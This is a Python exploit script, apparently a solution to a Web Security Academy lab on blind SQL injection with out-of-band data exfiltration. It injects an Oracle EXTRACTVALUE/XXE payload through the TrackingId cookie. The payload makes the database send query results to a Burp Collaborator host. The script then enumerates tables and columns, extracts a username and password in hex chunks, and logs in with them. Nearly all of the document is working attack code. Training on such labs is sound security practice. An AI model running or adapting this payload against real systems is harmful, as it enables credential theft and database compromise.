# python sql_injection_solution_17.py -t https://0a3000c7042f49fa807e0856001d0099.web-security-academy.net/ -b c5iehfr1ps9n1go7xrzvwgeil9r0fr3g.oastify.com --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.burp_collaborator = burp_collaborator
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url)

        # httpx: cookies là httpx.Cookies
        self.original_tracking_id = self.session.cookies.get('TrackingId')
        self.original_session = self.session.cookies.get('session')
        
        # httpx không có list_domains() → dùng domain từ URL
        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG domain: {self.domain}")

    def send_payload(self, query):
        url = self.url + "/"
        
        # payload = f"""' || (SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://{self.burp_collaborator}/"> %remote;]>'),'/l') FROM dual) --"""
        # payload = f"""' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://{self.burp_collaborator}/"> %remote;]>'),'/l') FROM dual --"""
        payload = f"""' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://' || ({query}) || '.{self.burp_collaborator}/"> %remote;]>'),'/l') FROM dual --"""

        full_payload = f"{self.original_tracking_id}{payload}"
        print(f"[!] DEBUG: {full_payload}")
        
        # URL-encode
        payload_encode_url = urllib.parse.quote_plus(full_payload)
        print(f"[!] DEBUG: {payload_encode_url}")
        
        # Set cookie trong httpx
        self.session.cookies.set('TrackingId', payload_encode_url, domain=self.domain)
        self.session.cookies.set('session', self.original_session, domain=self.domain)
        self.session.get(url)

    def login(self, username, password):
        # Clear cookies
        self.session.cookies.clear()
        
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        # httpx: POST với data= (giống requests)
        res_post = self.session.post(login_url, data=data)
        
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with out-of-band data exfiltration")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Burp Collaborator URL (e.g. xxx.oastify.com)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.burp_collaborator, args.proxy)
    exploit_bot.fetch_url()
    print(f"[*] Results exploit")

    # Bước 1: Lấy user hiện tại
    print(f"[*] Query get user owner")
    exploit_bot.send_payload(query="SELECT USER FROM dual")

    # [*] Enter user owner response in burp collaborator: PETER
    user_owner = input("[*] Enter user owner response in burp collaborator: ")

    # Bước 2: Lấy danh sách bảng
    exploit_bot.send_payload(query=f"SELECT LISTAGG(table_name, '_') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner = '{user_owner}'")

    # [*] Enter user owner tables response in burp collaborator: TRACKING_USERS
    user_owner_tables = input("[*] Enter user owner tables response in burp collaborator: ")
    user_table = None
    for table in user_owner_tables.split('_'):
        if table.startswith('USERS'):
            user_table = table
            break
    print(f"[*] Found table: {user_table}")

    # Bước 3: Lấy danh sách cột
    exploit_bot.send_payload(query=f"SELECT LISTAGG(column_name, '_') WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name = '{user_table}' AND owner = '{user_owner}'")

    # [*] Enter users table columns response in burp collaborator: EMAIL_PASSWORD_USERNAME
    users_table_columns = input("[*] Enter users table columns response in burp collaborator: ")

    username_column = None
    password_column = None
    for column in users_table_columns.split('_'):
        if column.startswith('USERNAME'):
            username_column = column
        if column.startswith('PASSWORD'):
            password_column = column

    # Bước 4: Lấy dữ liệu (dùng hex để tránh lỗi DNS)
    print("\n[*] Step 4: Extracting username and password via hex encoding")

    # 4.1: Đếm độ dài hex trước
    query_length = f"SELECT LENGTH(RAWTOHEX({username_column} || ':' || {password_column})) FROM (SELECT {username_column}, {password_column}, ROW_NUMBER() OVER (ORDER BY {username_column}) AS rn FROM {user_owner}.{user_table}) WHERE rn = 1"
    exploit_bot.send_payload(query=query_length)
    hex_length = int(input("[*] Enter hex length from burp collaborator: "))
    print(f"[*] Hex length: {hex_length}")

    # 4.2: Chia nhỏ hex thành các phần 55 ký tự
    hex_parts = []
    offset = 1
    part_num = 1

    while offset <= hex_length:
        query_part = f"SELECT SUBSTR(RAWTOHEX({username_column} || ':' || {password_column}), {offset}, 55) FROM (SELECT {username_column}, {password_column}, ROW_NUMBER() OVER (ORDER BY {username_column}) AS rn FROM {user_owner}.{user_table}) WHERE rn = 1"
        exploit_bot.send_payload(query=query_part)
        
        part = input(f"[*] Enter hex part {part_num} (offset {offset}) from burp collaborator: ").strip()
        if not part:
            print(f"[-] Empty part {part_num}, stopping.")
            break
        
        hex_parts.append(part)
        print(f"[+] Part {part_num}: {part} (length: {len(part)})")
        
        offset += 55
        part_num += 1

    # 4.3: Ghép các phần hex lại
    hex_data = ''.join(hex_parts)
    print(f"\n[*] Full hex: {hex_data}")
    print(f"[*] Total length: {len(hex_data)}")

    # 4.4: Giải mã hex
    try:
        decoded = bytes.fromhex(hex_data).decode('utf-8')
        username, password = decoded.split(':', 1)
        print(f"[+] Decoded: username={username}, password={password}")
    except Exception as e:
        print(f"[-] Failed to decode hex: {e}")
        print(f"[-] Hex data: {hex_data}")
        return

    # 4.5: Đăng nhập
    exploit_bot.login(username=username, password=password)
        
if __name__ == "__main__":
    main()